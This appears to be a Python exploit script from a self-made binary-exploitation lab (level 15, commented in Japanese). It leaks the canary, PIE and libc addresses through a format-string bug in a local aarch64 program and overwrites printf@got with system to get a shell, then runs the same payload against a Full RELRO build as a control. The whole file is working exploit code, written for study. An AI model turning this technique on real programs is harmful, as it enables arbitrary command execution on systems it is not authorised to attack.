"""部分 RELRO の printf@got を system に差し替える（Lv15）。"""

from .common import *  # noqa: F401,F403

def _attack(binary_name: str) -> bool:
    """`binary_name` に GOT 書き換えを撃ち、「uid= が出たか（＝シェルが取れたか）」を返す。"""
    elf = ELF(f"./{binary_name}", checksec=False)
    libc = ELF(LIBC_PATH, checksec=False)
    # %45$p が指すのは common.LIBC_RET_OFF と同じ戻り先（実測で同値）。定数は1か所に置く。
    LIBC_OFF = LIBC_RET_OFF

    for attempt in range(1, 31):
        io = process(f"./{binary_name}")
        io.sendline(b"%41$p.%43$p.%45$p")
        line = io.recvline(timeout=3).decode(errors="replace").strip()
        try:
            canary_v, ret_v, libc_v = (int(x, 16) for x in line.split("."))
        except ValueError:
            io.close()
            continue

        pie = pie_from_ret(elf, ret_v)
        libc_base = libc_v - LIBC_OFF
        if pie & 0xFFF or libc_base & 0xFFF or not pie or not libc_base:
            io.close()
            continue

        got = pie + elf.got["printf"]
        system = libc_base + libc.symbols["system"]
        payload = fmtpayload.build_payload(
            system, [got + 2 * i for i in range(3)],
            first_index=17, ptr_offset=64, terminate=True)
        if len(payload) > 256 or not clean(payload):
            io.close()
            continue

        log.info(f"{binary_name}: pie={pie:#x} libc={libc_base:#x} printf@got={got:#x} (attempt {attempt})")
        try:
            io.sendline(payload)
            io.recvline(timeout=3)          # 書き込みの echo
            io.sendline(b"id")              # scanf("%s") なので空白なしの1語
            out = io.recvall(timeout=4).decode(errors="replace")
        except (EOFError, BrokenPipeError):
            # Full RELRO 側は書き込みで SIGSEGV するので、ここに来るのが期待どおり
            out = ""
        io.close()
        return "uid=" in out
    return False


def run_level15() -> bool:
    """部分 RELRO の GOT を書式文字列で書き換える。

    Full RELRO（Lv12 の題材）では GOT が読み取り専用になるので、書けるのはスタックの
    戻り先だけだった。`-Wl,-z,relro,-z,lazy` にすると GOT が書けるようになるので、
    `printf@got` を `system` に差し替えてしまえる。次の `printf(buf)` が `system(buf)`
    になって、入力がそのままコマンドとして走る。

    リークは3つ。%41$p が canary、%43$p が main+0xc（PIE）、%45$p が libc の戻り先。
    """
    elf = ELF("./hello_aarch64_fmt_lazy", checksec=False)
    libc = ELF(LIBC_PATH, checksec=False)
    # %45$p が指すのは common.LIBC_RET_OFF と同じ戻り先（実測で同値）。定数は1か所に置く。
    LIBC_OFF = LIBC_RET_OFF

    for attempt in range(1, 31):
        io = process("./hello_aarch64_fmt_lazy")
        io.sendline(b"%41$p.%43$p.%45$p")
        line = io.recvline(timeout=3).decode(errors="replace").strip()
        try:
            canary_v, ret_v, libc_v = (int(x, 16) for x in line.split("."))
        except ValueError:
            io.close()
            continue

        pie = pie_from_ret(elf, ret_v)
        libc_base = libc_v - LIBC_OFF
        if pie & 0xFFF or libc_base & 0xFFF or not pie or not libc_base:
            io.close()
            continue

        got = pie + elf.got["printf"]
        system = libc_base + libc.symbols["system"]
        # 上位 2 バイトは 0 のままなので 3 ハーフ。ポインタは buf+64（17 番目以降の引数）。
        payload = fmtpayload.build_payload(
            system, [got + 2 * i for i in range(3)],
            first_index=17, ptr_offset=64, terminate=True)
        if len(payload) > 256 or not clean(payload):
            io.close()
            continue

        log.success(f"pie={pie:#x} libc={libc_base:#x} printf@got={got:#x} system={system:#x} (attempt {attempt})")
        io.sendline(payload)
        io.recvline(timeout=3)              # 書き込みの echo
        io.sendline(b"id")                  # scanf("%s") なので空白なしの1語
        out = io.recvall(timeout=4).decode(errors="replace")
        print(out[-200:])
        # コマンドは printf(buf) 経由で走るので、echo ではなく id の出力で判定する
        ok_lazy = "uid=" in out
        break
    else:
        log.failure("部分 RELRO 側でもシェルが取れなかった")
        return False

    # 対照: 同じペイロードを Full RELRO 版（hello_aarch64_fmt）に撃つ。GOT が
    # 起動時に読み取り専用なので %hn が SIGSEGV になり、シェルは取れないはず。
    # 「Partial RELRO だったから通った」を、1 フラグ違いのビルドで示す（x64 の Lv15・
    # armhf の Lv11 と同じ切り分け）。
    ok_full = _attack("hello_aarch64_fmt")
    log.info(f"Full RELRO（hello_aarch64_fmt）: シェルが取れた={ok_full}（期待は False）")
    if ok_full:
        log.failure("Full RELRO でも GOT が書けてしまった（題材のビルドを確認）")
        return False
    return ok_lazy


def run() -> bool:
    return run_level15()
